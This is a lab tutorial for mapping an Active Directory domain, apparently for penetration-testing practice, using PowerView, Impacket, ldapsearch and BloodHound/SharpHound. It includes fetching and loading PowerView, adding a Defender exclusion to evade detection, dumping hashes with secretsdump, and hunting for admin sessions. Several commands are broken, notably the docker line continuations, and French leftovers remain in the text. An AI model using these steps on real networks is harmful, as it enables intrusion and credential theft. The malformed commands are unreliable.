---
description: >-
  Active Directory enumeration workflows for users, groups, computers, GPOs, shares, ACLs, domain controllers, BloodHound, PowerView, LDAP, and Impacket.
icon: magnifying-glass
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Active Directory Enumeration

Enumeration playbook for mapping an Active Directory domain from Windows and Linux using native commands, PowerView, LDAP, rpcclient, SharpHound, and BloodHound.

## Contents

| Topic | Scope |
| --- | --- |
| [PowerView](#powerview) | Active Directory security notes for PowerView, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Local Machine Enumeration](#local-machine-enumeration) | Active Directory security notes for Local Machine Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Remote SAM Enumeration](#remote-sam-enumeration) | Active Directory security notes for Remote SAM Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Impacket and rpcclient](#impacket-and-rpcclient) | Active Directory security notes for Impacket and rpcclient, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Active Directory PowerShell Module](#active-directory-powershell-module) | Active Directory security notes for Active Directory PowerShell Module, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [NTDS and Domain Controllers](#ntds-and-domain-controller-enumeration) | Active Directory security notes for NTDS and Domain Controller Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Domain Users](#domain-user-enumeration) | Active Directory security notes for Domain User Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Domain Computers](#domain-computer-enumeration) | Active Directory security notes for Domain Computer Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Domain Groups](#domain-group-enumeration) | Active Directory security notes for Domain Group Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Network Shares](#network-share-enumeration) | Active Directory security notes for Network Share Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Organizational Units](#organizational-unit-enumeration) | Active Directory security notes for Organizational Unit Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [GPO Enumeration](#gpo-enumeration) | Active Directory security notes for GPO enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Active Directory ACLs](#active-directory-acl-enumeration) | Active Directory security notes for Active Directory ACL Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Forest Enumeration](#forest-enumeration) | Active Directory security notes for Forest Enumeration, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Local Admin Access](#local-admin-access-discovery) | Active Directory security notes for Search for local administrator access, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [LDAP Search](#ldapsearch) | Active Directory security notes for LDAP Search, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Pywerview](#pywerview) | Active Directory security notes for Pywerview, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [JXplorer](#jxplorer) | Active Directory security notes for JXplorer, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [BloodHound Installation](#bloodhound-installation) | Active Directory security notes for BloodHound Installation, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [SharpHound Collection](#sharphound-collection) | Active Directory security notes for Collection with SharpHound, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [BloodHound Analysis](#bloodhound-analysis) | Active Directory security notes for Analysis in BloodHound, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [BloodHound Custom Queries](#custom-queries-bloodhound) | Active Directory security notes for BloodHound Custom Queries, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |

## PowerView <a href="#powerview" id="powerview"></a>

{% embed url="https://github.com/PowerShellMafia/PowerSploit" %}

### Purpose of PowerView <a href="#powerview-purpose-of-powerview" id="powerview-purpose-of-powerview"></a>

**PowerView** is a PowerShell module used for Active Directory enumeration.

In particular, it allows you to retrieve information on:

* domain users;
* groups;
* computers;
* active sessions;
* network shares;
* GPOs;
* ACLs;
* domain controllers;
* forest and domain relationships.

In this lab:

* on `WS01`, we use **PowerView**;
* on `WS02`, we instead use native PowerShell commands or the Active Directory module.

### PowerView Recovery <a href="#powerview-powerview-recovery" id="powerview-powerview-recovery"></a>

We retrieve the following script from the **PowerSploit** project:

```bash
PowerSploit/Recon/PowerView.ps1
```

From the Windows machine, you can download it with:

```powershell
iwr -uri "http://172.16.0.2:8000/PowerView.ps1" -OutFile "PowerView.ps1"
```

### Problem with Windows Defender <a href="#powerview-problem-with-windows-defender" id="powerview-problem-with-windows-defender"></a>

By default, **Windows Defender** can block `PowerView.ps1`, as it is often detected as an offensive tool.

In a lab environment, you can add the current folder as an exclusion.

To run in PowerShell administrator:

```powershell
Add-MpPreference -ExclusionPath (Get-Location).Path
```

Then, we import PowerView:

```powershell
. ./PowerView.ps1
```

The dot followed by a space loads the script functions into the current PowerShell session.

<figure><img src="../../.gitbook/assets/image (3195).png" alt=""><figcaption></figcaption></figure>

---

## Local Machine Enumeration <a href="#local-machine-enumeration" id="local-machine-enumeration"></a>

### Basic user and machine information <a href="#local-machine-enumeration-basic-user-and-machine-information" id="local-machine-enumeration-basic-user-and-machine-information"></a>

Show current user name:

```powershell
$env:Username
```

Show user domain:

```powershell
$env:UserDomain
```

Show machine name:

```powershell
$env:ComputerName
```

These commands quickly identify:

* which user we work with;
* what machine we are on;
* in which domain or workgroup you are connected.

### Enumeration of local groups <a href="#local-machine-enumeration-enumeration-of-local-groups" id="local-machine-enumeration-enumeration-of-local-groups"></a>

With PowerView:

```powershell
Get-NetLocalGroup
```

With native PowerShell:

```powershell
Get-LocalGroup
```

These commands display the machine's local groups, for example:

* `Administrators`
* `Users`
* `Remote Desktop Users`
* `Guests`

### View members of the Administrators group <a href="#local-machine-enumeration-view-members-of-the-administrators-group" id="local-machine-enumeration-view-members-of-the-administrators-group"></a>

With PowerView:

```powershell
Get-NetLocalGroupMember -Groupname Administrators | Select-Object MemberName, IsGroup, IsDomain
```

With native PowerShell:

```powershell
Get-LocalGroupMember -Group Administrators
```

This step is important to identify:

* local administrators;
* domain groups added locally;
* users with elevated privileges on the machine.

### See the groups a user belongs to <a href="#local-machine-enumeration-see-the-groups-a-user-belongs-to" id="local-machine-enumeration-see-the-groups-a-user-belongs-to"></a>

With PowerView:

```powershell
Get-NetGroup -UserName "user1" | select name
```

This allows you to know which groups a specific user is in.

Example of interest:

* check if `user1` belongs to a privileged group;
* identify interesting groups like `Administrators`, `RDPUsers`, `Executives`, etc.

---

## Remote SAM Enumeration <a href="#remote-sam-enumeration" id="remote-sam-enumeration"></a>

### Principle <a href="#remote-sam-enumeration-principle" id="remote-sam-enumeration-principle"></a>

SAM signifie **Security Account Manager**.

It contains information about:

* local accounts;
* local groups;
* memberships in local groups.

On older versions of Windows, before Windows 10 and Windows Server 2016, it was often possible to enumerate certain SAM information remotely without elevated privileges.

### Enumerate local groups of a remote machine <a href="#remote-sam-enumeration-enumerate-local-groups-of-a-remote-machine" id="remote-sam-enumeration-enumerate-local-groups-of-a-remote-machine"></a>

With PowerView:

```powershell
Get-NetLocalGroup -ComputerName WS02
```

This command attempts to retrieve the local groups present on `WS02`.

### Alternative without PowerView <a href="#remote-sam-enumeration-alternative-without-powerview" id="remote-sam-enumeration-alternative-without-powerview"></a>

With PowerShell Remoting:

```powershell
Invoke-Command -ScriptBlock { Get-LocalGroupMember -Group Administrators } -ComputerName WS02
```

This command executes `Get-LocalGroupMember` directly on `WS02`.

It generally requires that:

* PowerShell Remoting is enabled;
* the user has the necessary rights;
* network and firewall rules allow it.

### View users connected to a remote machine <a href="#remote-sam-enumeration-view-users-connected-to-a-remote-machine" id="remote-sam-enumeration-view-users-connected-to-a-remote-machine"></a>

With PowerView:

```powershell
Get-NetLoggedon
```

This command identifies the users currently authenticated on a machine.

It is useful to know:

* where a user is logged in;
* if an administrator is active on a machine;
* which machines may be of interest for further analysis.

### See the sessions opened to your machine <a href="#remote-sam-enumeration-see-the-sessions-opened-to-your-machine" id="remote-sam-enumeration-see-the-sessions-opened-to-your-machine"></a>

With PowerView:

```powershell
Get-NetSession
```

This command displays the SMB sessions established to the machine.

For example, if a user tries to access:

```bash
//WS01/c$
```

<figure><img src="../../.gitbook/assets/image (3196).png" alt=""><figcaption></figcaption></figure>

Then the connection can appear in visible sessions.

---

## Impacket and rpcclient <a href="#impacket-and-rpcclient" id="impacket-and-rpcclient"></a>

### Local DNS Configuration <a href="#impacket-and-rpcclient-local-dns-configuration" id="impacket-and-rpcclient-local-dns-configuration"></a>

On the Linux machine, we add the DNS resolutions in `/etc/hosts`:

{% code overflow="wrap" %}
```bash
172.16.0.10 WS01.whoami.local
172.16.0.20 WS02.whoami.local
172.16.0.100 DC01.whoami.local
```
{% endcode %}

This allows machine names to be used instead of IP addresses.

### Enumeration with rpcclient <a href="#impacket-and-rpcclient-enumeration-with-rpcclient" id="impacket-and-rpcclient-enumeration-with-rpcclient"></a>

Connection with a domain user:

{% code overflow="wrap" %}
```bash
rpcclient -U "whoami/user1" WS01.whoami.local
```
{% endcode %}

`rpcclient` can query specific Windows RPC services.

It can be used to list:

* users;
* groups;
* some SAM information;
* certain domain information depending on the rights available.

<figure><img src="../../.gitbook/assets/image (3197).png" alt=""><figcaption></figcaption></figure>

### Enumeration with Impacket <a href="#impacket-and-rpcclient-enumeration-with-impacket" id="impacket-and-rpcclient-enumeration-with-impacket"></a>

#### sync dump <a href="#impacket-and-rpcclient-sync-dump" id="impacket-and-rpcclient-sync-dump"></a>

{% code overflow="wrap" %}
```bash
samrdump.py 'whoami/user2'@WS02.whoami.local
```
{% endcode %}

`samrdump.py` allows you to list SAM information accessible remotely.

<figure><img src="../../.gitbook/assets/image (3198).png" alt=""><figcaption></figcaption></figure>

#### secretsdump <a href="#impacket-and-rpcclient-secretsdump" id="impacket-and-rpcclient-secretsdump"></a>

{% code overflow="wrap" %}
```bash
secretsdump.py 'whoami/user2'@WS02.whoami.local
```
{% endcode %}

`secretsdump.py` is more sensitive: it is used to extract secrets or hashes when the user has the necessary rights.

In a lab, you can test with a user with elevated permissions.

### Listen to sessions with NetView <a href="#impacket-and-rpcclient-listen-to-sessions-with-netview" id="impacket-and-rpcclient-listen-to-sessions-with-netview"></a>

{% code overflow="wrap" %}
```bash
netview.py 'whoami/administrador' -target WS01.whoami.local
```
{% endcode %}

This command allows you to observe certain sessions or connections linked to a target machine.

Then, we can create an SMB connection to the machine:

{% code overflow="wrap" %}
```bash
dir //WS01/c$
```
{% endcode %}

If a session is established, it may be visible with the enumeration tools.

<figure><img src="../../.gitbook/assets/image (3199).png" alt=""><figcaption></figcaption></figure>

---

## Active Directory PowerShell Module <a href="#active-directory-powershell-module" id="active-directory-powershell-module"></a>

### Objective <a href="#active-directory-powershell-module-objective" id="active-directory-powershell-module-objective"></a>

The Active Directory module allows you to use commands like:

{% code overflow="wrap" %}
```powershell
Get-ADDomain
Get-ADUser
Get-ADComputer
Get-ADDomainController
```
{% endcode %}

On a domain controller, this module is generally available by default.

On a classic Windows 10 machine, it is often not installed.

<figure><img src="../../.gitbook/assets/image (3200).png" alt=""><figcaption></figcaption></figure>

### Load domain information <a href="#active-directory-powershell-module-load-domain-information" id="active-directory-powershell-module-load-domain-information"></a>

On the domain controller:

```bash
Get-ADDomain
```

This command returns important information such as:

* the name of the domain;
* the SID of the domain;
* the functional mode of the domain;
* the forest;
* the primary domain controller;
* the infrastructure master;
* AD configuration information.

### Use the module on a machine without RSAT <a href="#active-directory-powershell-module-use-the-module-on-a-machine-without-rsat" id="active-directory-powershell-module-use-the-module-on-a-machine-without-rsat"></a>

The DLL can be retrieved from the DC:

{% code overflow="wrap" %}
```bash
C:/Windows/Microsoft.Net/assembly/GAC_64/Microsoft.ActiveDirectory.Management/v4.0_10.0.0.0__31bf3856ad364e35/Microsoft.ActiveDirectory.Management.dll
```
{% endcode %}

We then copy it to `WS02`, then import it:

{% code overflow="wrap" %}
```powershell
Import-Module ./Microsoft.ActiveDirectory.Management.dll
```
{% endcode %}

Then we can test:

{% code overflow="wrap" %}
```powershell
Get-ADDomain
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3201).png" alt=""><figcaption></figcaption></figure>

### Alternative with PowerView <a href="#active-directory-powershell-module-alternative-with-powerview" id="active-directory-powershell-module-alternative-with-powerview"></a>

Without an Active Directory module, PowerView offers equivalent commands.

Obtain domain information:

{% code overflow="wrap" %}
```powershell
Get-NetDomain
```
{% endcode %}

Get the domain policy:

{% code overflow="wrap" %}
```powershell
Get-DomainPolicy
```
{% endcode %}

Display the `SystemAccess` section:

{% code overflow="wrap" %}
```powershell
(Get-DomainPolicy)."SystemAccess"
```
{% endcode %}

This allows you to obtain information such as:

* password policy;
* account lockout;
* the maximum age of the password;
* domain security settings.

---

## NTDS and Domain Controller Enumeration <a href="#ntds-and-domain-controller-enumeration" id="ntds-and-domain-controller-enumeration"></a>

### With the Active Directory module <a href="#ntds-and-domain-controller-enumeration-with-the-active-directory-module" id="ntds-and-domain-controller-enumeration-with-the-active-directory-module"></a>

To obtain domain controller information:

{% code overflow="wrap" %}
```powershell
Get-ADDomainController
```
{% endcode %}

This command can return:

* the DC name;
* its hostname;
* its AD site;
* its IPv4 address;
* its roles;
* its domain;
* its forest.

<figure><img src="../../.gitbook/assets/image (3202).png" alt=""><figcaption></figcaption></figure>

### With PowerView <a href="#ntds-and-domain-controller-enumeration-with-powerview" id="ntds-and-domain-controller-enumeration-with-powerview"></a>

{% code overflow="wrap" %}
```powershell
Get-NetDomainController
```
{% endcode %}

Equivalent command with PowerView.

It allows you to quickly identify the domain controller(s).

---

## Domain User Enumeration <a href="#domain-user-enumeration" id="domain-user-enumeration"></a>

### With the Active Directory module <a href="#domain-user-enumeration-with-the-active-directory-module" id="domain-user-enumeration-with-the-active-directory-module"></a>

List all users:

{% code overflow="wrap" %}
```powershell
Get-ADUser -Filter *
```
{% endcode %}

Filter interesting information:

{% code overflow="wrap" %}
```powershell
Get-ADUser -Filter * | select Name,ObjectClass,ObjectGuid
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3203).png" alt=""><figcaption></figcaption></figure>

### With PowerView <a href="#domain-user-enumeration-with-powerview" id="domain-user-enumeration-with-powerview"></a>

List users:

{% code overflow="wrap" %}
```ps
Get-NetUser
```
{% endcode %}

Filter specific fields:

{% code overflow="wrap" %}
```powershell
Get-NetUser | select name, lastlogoff, lastlogon
```
{% endcode %}

PowerView often provides more directly exploitable information, for example:

* number of logons;
* last connection;
* last connection failure;
* account creation date;
* date of last password change;
* account attributes.

<figure><img src="../../.gitbook/assets/image (3204).png" alt=""><figcaption></figcaption></figure>

---

## Domain Computer Enumeration <a href="#domain-computer-enumeration" id="domain-computer-enumeration"></a>

### With the Active Directory module <a href="#domain-computer-enumeration-with-the-active-directory-module" id="domain-computer-enumeration-with-the-active-directory-module"></a>

List all computers:

{% code overflow="wrap" %}
```powershell
Get-ADComputer -Filter *
```
{% endcode %}

Filter the information:

{% code overflow="wrap" %}
```powershell
Get-ADComputer -Filter *  | select DNSHostName, Name, SID
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3205).png" alt=""><figcaption></figcaption></figure>

### With PowerView <a href="#domain-computer-enumeration-with-powerview" id="domain-computer-enumeration-with-powerview"></a>

{% code overflow="wrap" %}
```powershell
Get-NetComputer
```
{% endcode %}

This command allows you to retrieve information such as:

* the name of the machine;
* the operating system;
* the Windows version;
* the SAM account type;
* the date of the last machine password change.

<figure><img src="../../.gitbook/assets/image (3206).png" alt=""><figcaption></figcaption></figure>

### Check if the machines are turned on <a href="#domain-computer-enumeration-check-if-the-machines-are-turned-on" id="domain-computer-enumeration-check-if-the-machines-are-turned-on"></a>

{% code overflow="wrap" %}
```powershell
Get-NetComputer -Ping | select name,operatingsystem
```
{% endcode %}

This command allows you to identify the machines that can be reached on the network.

<figure><img src="../../.gitbook/assets/image (3207).png" alt=""><figcaption></figcaption></figure>

---

## Domain Group Enumeration <a href="#domain-group-enumeration" id="domain-group-enumeration"></a>

### List groups <a href="#domain-group-enumeration-list-groups" id="domain-group-enumeration-list-groups"></a>

With PowerView:

{% code overflow="wrap" %}
```ps
Get-DomainGroup
```
{% endcode %}

This command gives information like:

* group name;
* date of creation;
* description ;
* type of group;
* associated attributes.

<figure><img src="../../.gitbook/assets/{FF6789EF-076C-4456-8D67-BE362A26F6A4}.png" alt=""><figcaption></figcaption></figure>

### View group members <a href="#domain-group-enumeration-view-group-members" id="domain-group-enumeration-view-group-members"></a>

{% code overflow="wrap" %}
```powershell
Get-NetGroupMember -Identity "Administrators"
```
{% endcode %}

Filter only member names:

```powershell
Get-NetGroupMember -Identity "Administrators" | select MemberName
```

<figure><img src="../../.gitbook/assets/{784AA820-0852-4738-BBA7-B57AF8F43CAD}.png" alt=""><figcaption></figcaption></figure>

This allows you to quickly identify users or groups that are members of a sensitive group.

---

## Network Share Enumeration <a href="#network-share-enumeration" id="network-share-enumeration"></a>

### Find domain shares <a href="#network-share-enumeration-find-domain-shares" id="network-share-enumeration-find-domain-shares"></a>

{% code overflow="wrap" %}
```powershell
Find-DomainShare
```
{% endcode %}

This command searches for shared resources accessible on the domain.

Examples of interesting shares:

* `SYSVOL`
* `NETLOGON`
* user shares;
* administrative shares;
* folders containing scripts or configuration files.

<figure><img src="../../.gitbook/assets/{B156C546-AB8D-4ACE-8925-43B6698CB6C5}.png" alt=""><figcaption></figcaption></figure>

---

## Organizational Unit Enumeration <a href="#organizational-unit-enumeration" id="organizational-unit-enumeration"></a>

### List the OUs <a href="#organizational-unit-enumeration-list-the-ous" id="organizational-unit-enumeration-list-the-ous"></a>

{% code overflow="wrap" %}
```powershell
Get-NetOu
```
{% endcode %}

OUs, or **Organizational Units**, are used to organize Active Directory objects.

Elles peuvent contenir :

* users;
* computers;
* groups;
* other OUs.

<figure><img src="../../.gitbook/assets/image (3208).png" alt=""><figcaption></figcaption></figure>

They are important because GPOs can be applied to them.

---

## GPO enumeration <a href="#gpo-enumeration" id="gpo-enumeration"></a>

### List read GPO <a href="#gpo-enumeration-list-read-gpo" id="gpo-enumeration-list-read-gpo"></a>

{% code overflow="wrap" %}
```ps
Get-NetGPO
```
{% endcode %}

Display only the names:

{% code overflow="wrap" %}
```bash
Get-NetGPO | select displayname
```
{% endcode %}

GPOs, or **Group Policy Objects**, allow you to apply security or configuration policies.

They can contain important information such as:

* login scripts;
* configurations locales ;
* firewall rules;
* security settings;
* user restrictions;
* local groups configured by GPO.

### GPOs linked to a computer <a href="#gpo-enumeration-gpos-linked-to-a-computer" id="gpo-enumeration-gpos-linked-to-a-computer"></a>

This command allows you to identify the GPOs applied to a specific machine.

{% code overflow="wrap" %}
```powershell
Get-NetGPO -ComputerIdentify WS02
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3209).png" alt=""><figcaption></figcaption></figure>

---

## Active Directory ACL Enumeration <a href="#active-directory-acl-enumeration" id="active-directory-acl-enumeration"></a>

### Principle <a href="#active-directory-acl-enumeration-principle" id="active-directory-acl-enumeration-principle"></a>

ACLs, or **Access Control Lists**, define the permissions applied to an Active Directory object.

They identify who can:

* read an object;
* modify an object;
* change password ;
* add a member to a group;
* take control of an object;
* delegate permissions.

### List ACLs <a href="#active-directory-acl-enumeration-list-acls" id="active-directory-acl-enumeration-list-acls"></a>

```powershell
Get-ObjectAcl
```

### ACL of a specific object <a href="#active-directory-acl-enumeration-acl-of-a-specific-object" id="active-directory-acl-enumeration-acl-of-a-specific-object"></a>

```powershell
Get-ObjectAcl -SamAccountName user1
```

This command allows you to analyze the permissions applied to the user `user1`.

<figure><img src="../../.gitbook/assets/image (3210).png" alt=""><figcaption></figcaption></figure>

---

## Forest Enumeration <a href="#forest-enumeration" id="forest-enumeration"></a>

### See forest areas <a href="#forest-enumeration-see-forest-areas" id="forest-enumeration-see-forest-areas"></a>

{% code overflow="wrap" %}
```bash
Get-NetForestDomain
```
{% endcode %}

This command allows you to identify the domains present in the Active Directory forest.

Useful to identify:

* child domains;
* inter-domain relationships;
* broader attack surfaces in a multi-domain lab.

<figure><img src="../../.gitbook/assets/image (3211).png" alt=""><figcaption></figcaption></figure>

---

## Search for local administrator access <a href="#local-admin-access-discovery" id="local-admin-access-discovery"></a>

### Find machines where user is local admin <a href="#local-admin-access-discovery-find-machines-where-user-is-local-admin" id="local-admin-access-discovery-find-machines-where-user-is-local-admin"></a>

{% code overflow="wrap" %}
```powershell
Find-LocalAdminAccess -Verbose
```
{% endcode %}

This command tests on which machines the current user has local administrator rights.

This is a very useful command in the post-compromise enumeration phase in a lab.

<figure><img src="../../.gitbook/assets/image (3212).png" alt=""><figcaption></figcaption></figure>

### List local administrators on multiple machines <a href="#local-admin-access-discovery-list-local-administrators-on-multiple-machines" id="local-admin-access-discovery-list-local-administrators-on-multiple-machines"></a>

{% code overflow="wrap" %}
```powershell
Invoke-EnumerateLocalAdmin -Verbose
```
{% endcode %}

This command allows you to identify local administrators on multiple hosts in the domain.

<figure><img src="../../.gitbook/assets/image (3213).png" alt=""><figcaption></figcaption></figure>

### Find user sessions in a group <a href="#local-admin-access-discovery-find-user-sessions-in-a-group" id="local-admin-access-discovery-find-user-sessions-in-a-group"></a>

{% code overflow="wrap" %}
```powershell
Invoke-UserHunter -GroupName "RDPUsers"
```
{% endcode %}

This command searches for sessions established by users belonging to the `RDPUsers` group.

This command searches for sessions established by users belonging to the `RDPUsers` group.

This can help identify:

* on which machines a group is active;
* where some interesting users are connected;
* which machines deserve further analysis.

---

## LDAP Search <a href="#ldapsearch" id="ldapsearch"></a>

### Test anonymous LDAP access <a href="#ldapsearch-test-anonymous-ldap-access" id="ldapsearch-test-anonymous-ldap-access"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -b "DC=whoami,DC=local"
```
{% endcode %}

This command attempts to query LDAP without authentication.

In many modern environments, anonymous access is limited or disabled.

### LDAP connection with credentials <a href="#ldapsearch-ldap-connection-with-credentials" id="ldapsearch-ldap-connection-with-credentials"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "DC=whoami,DC=local"
```
{% endcode %}

Explanation:

| Option | Role                                |
| ------ | ----------------------------------- |
| `-x` | Simple authentication |
| `-H` | LDAP server address |
| `-D` | Identity used to log in |
| `-w` | Password |
| `-b` | Search DN database |

<figure><img src="../../.gitbook/assets/image (3214).png" alt=""><figcaption></figcaption></figure>

### List users in `CN=Users` <a href="#ldapsearch-list-users-in-cnusers" id="ldapsearch-list-users-in-cnusers"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "CN=Users,DC=whoami,DC=local"
```
{% endcode %}

Here, we are looking in the standard container `Users`.

### List an OU <a href="#ldapsearch-list-an-ou" id="ldapsearch-list-an-ou"></a>

If the users are in an organizational unit, we use `OU` instead of `CN`:

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "OU=Users,DC=whoami,DC=local"
```
{% endcode %}

Important difference:

| Element | Meaning |
| ------- | ----------------------------------------- |
| `CN`    | Common Name, container, or standard object |
| `OU`    | Organizational Unit                       |
| `DC`    | Domain Component                          |

### Search for a specific user <a href="#ldapsearch-search-for-a-specific-user" id="ldapsearch-search-for-a-specific-user"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "CN=user1,CN=Users,DC=whoami,DC=local"
```
{% endcode %}

This command directly targets the `user1` object.

<figure><img src="../../.gitbook/assets/image (3215).png" alt=""><figcaption></figcaption></figure>

### List computers <a href="#ldapsearch-list-computers" id="ldapsearch-list-computers"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "CN=computers,DC=whoami,DC=local"
```
{% endcode %}

Please note: in Active Directory, the standard container is generally called `CN=Computers`.

### List the built-in Administrators group <a href="#ldapsearch-list-the-built-in-administrators-group" id="ldapsearch-list-the-built-in-administrators-group"></a>

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "CN=Administrators,CN=Builtin,DC=whoami,DC=local"
```
{% endcode %}

This command targets the built-in local group `Administrators` in the `Builtin` container.

<figure><img src="../../.gitbook/assets/image (3216).png" alt=""><figcaption></figcaption></figure>

### Find the DN of a user <a href="#ldapsearch-find-the-dn-of-a-user" id="ldapsearch-find-the-dn-of-a-user"></a>

```bash
ldapsearch -x -H ldap://172.16.0.100 -D 'WHOAMI\user1' -w 'password' -b "CN=user1,CN=Users,DC=whoami,DC=local" | grep dn
```

Example result:

```bash
CN=user1,CN=Users,DC=whoami,DC=local
```

* The **DN**, or **Distinguished Name**, is the full LDAP path of the object.

---

## Pywerview <a href="#pywerview" id="pywerview"></a>

### Objective <a href="#pywerview-objective" id="pywerview-objective"></a>

**Pywerview** is a Python alternative to PowerView.

It allows you to perform Active Directory enumeration from Linux.

### Get domain controllers <a href="#pywerview-get-domain-controllers" id="pywerview-get-domain-controllers"></a>

{% code overflow="wrap" %}
```bash
pywerview get-netdomaincontroller -u user1 --dc-ip 172.16.0.100 -p 'password'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3217).png" alt=""><figcaption></figcaption></figure>

### Get users <a href="#pywerview-get-users" id="pywerview-get-users"></a>

{% code overflow="wrap" %}
```bash
pywerview get-netuser -u user1 --dc-ip 172.16.0.100 -p 'password'
```
{% endcode %}

### Get groups <a href="#pywerview-get-groups" id="pywerview-get-groups"></a>

{% code overflow="wrap" %}
```bash
pywerview get-netgroup -u user1 --dc-ip 172.16.0.100 -p 'password'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3219).png" alt="" width="563"><figcaption></figcaption></figure>

---

## JXplorer <a href="#jxplorer" id="jxplorer"></a>

### Objective <a href="#jxplorer-objective" id="jxplorer-objective"></a>

**JXplorer** is a graphical interface for browsing LDAP.

It is useful for viewing the Active Directory tree in a more intuitive way.

### Launch JXplorer <a href="#jxplorer-launch-jxplorer" id="jxplorer-launch-jxplorer"></a>

```bash
jxplorer
```

<figure><img src="../../.gitbook/assets/image (3221).png" alt=""><figcaption></figcaption></figure>

Then:

1. click **Connect**;
2. enter the LDAP server address;
3. enter the credentials;
4. enter the connection DN;
5. browse the LDAP tree.

<figure><img src="../../.gitbook/assets/image (3222).png" alt=""><figcaption></figcaption></figure>

---

## BloodHound Installation <a href="#bloodhound-installation" id="bloodhound-installation"></a>

{% embed url="https://github.com/SpecterOps/BloodHound-Legacy" %}

### Objective <a href="#bloodhound-installation-objective" id="bloodhound-installation-objective"></a>

**BloodHound** is a graph-based Active Directory analysis tool.

It can visualize:

* relationships between users, groups and machines;
* the paths of privilege;
* sessions;
* local administration rights;
* pathways to high-value accounts;
* Bad Active Directory configurations.

It is one of the best tools for quickly understanding security relationships in an AD domain.

### Installing Neo4j with Docker <a href="#bloodhound-installation-installing-neo4j-with-docker" id="bloodhound-installation-installing-neo4j-with-docker"></a>

BloodHound uses Neo4j as its graphics database.

Docker command:

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>sudo docker run /
</strong>    --name neo4j-bloodhound /
    -p 7474:7474 -p 7687:7687 /
    -d /
    -v ~/neo4j/data:/data /
    -v ~/neo4j/logs:/logs /
    --env NEO4J_AUTH=neo4j/jordanmacia/
    --env NEO4J_dbms_connector_bolt_tls_level=DISABLED /
    neo4j:4.4
</code></pre>

Points importants :

| Port | Utility |
| ------ | -------------------------------------- |
| `7474` | Interface web Neo4j                    |
| `7687` | Bolt connection used by BloodHound |

Neo4j credentials in the example:

```bash
neo4j / jordanmacia
```

<figure><img src="../../.gitbook/assets/image (3225).png" alt=""><figcaption></figcaption></figure>

### Launch BloodHound <a href="#bloodhound-installation-launch-bloodhound" id="bloodhound-installation-launch-bloodhound"></a>

{% code overflow="wrap" %}
```bash
bloodhound --no-sandbox &
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3226).png" alt=""><figcaption></figcaption></figure>

---

## Collection with SharpHound <a href="#sharphound-collection" id="sharphound-collection"></a>

#Collection with SharpHound

### Objective <a href="#sharphound-collection-objective" id="sharphound-collection-objective"></a>

**SharpHound** is the collector used by BloodHound.

It retrieves the Active Directory information necessary to create the graphs.

{% embed url="https://github.com/SpecterOps/BloodHound-Legacy/blob/master/Collectors/SharpHound.exe" %}

### Running on a Windows machine <a href="#sharphound-collection-running-on-a-windows-machine" id="sharphound-collection-running-on-a-windows-machine"></a>

On `WS01`, place `SharpHound.exe`, then execute:

{% code overflow="wrap" %}
```powershell
./SharpHound.exe -c All
```
{% endcode %}

The `-c All` option collects all available categories.

Examples of data collected:

users ;/
groups ;/
computers;
sessions ;/
ACL ;/
local administrators;
GPO ;/
domain relationships.

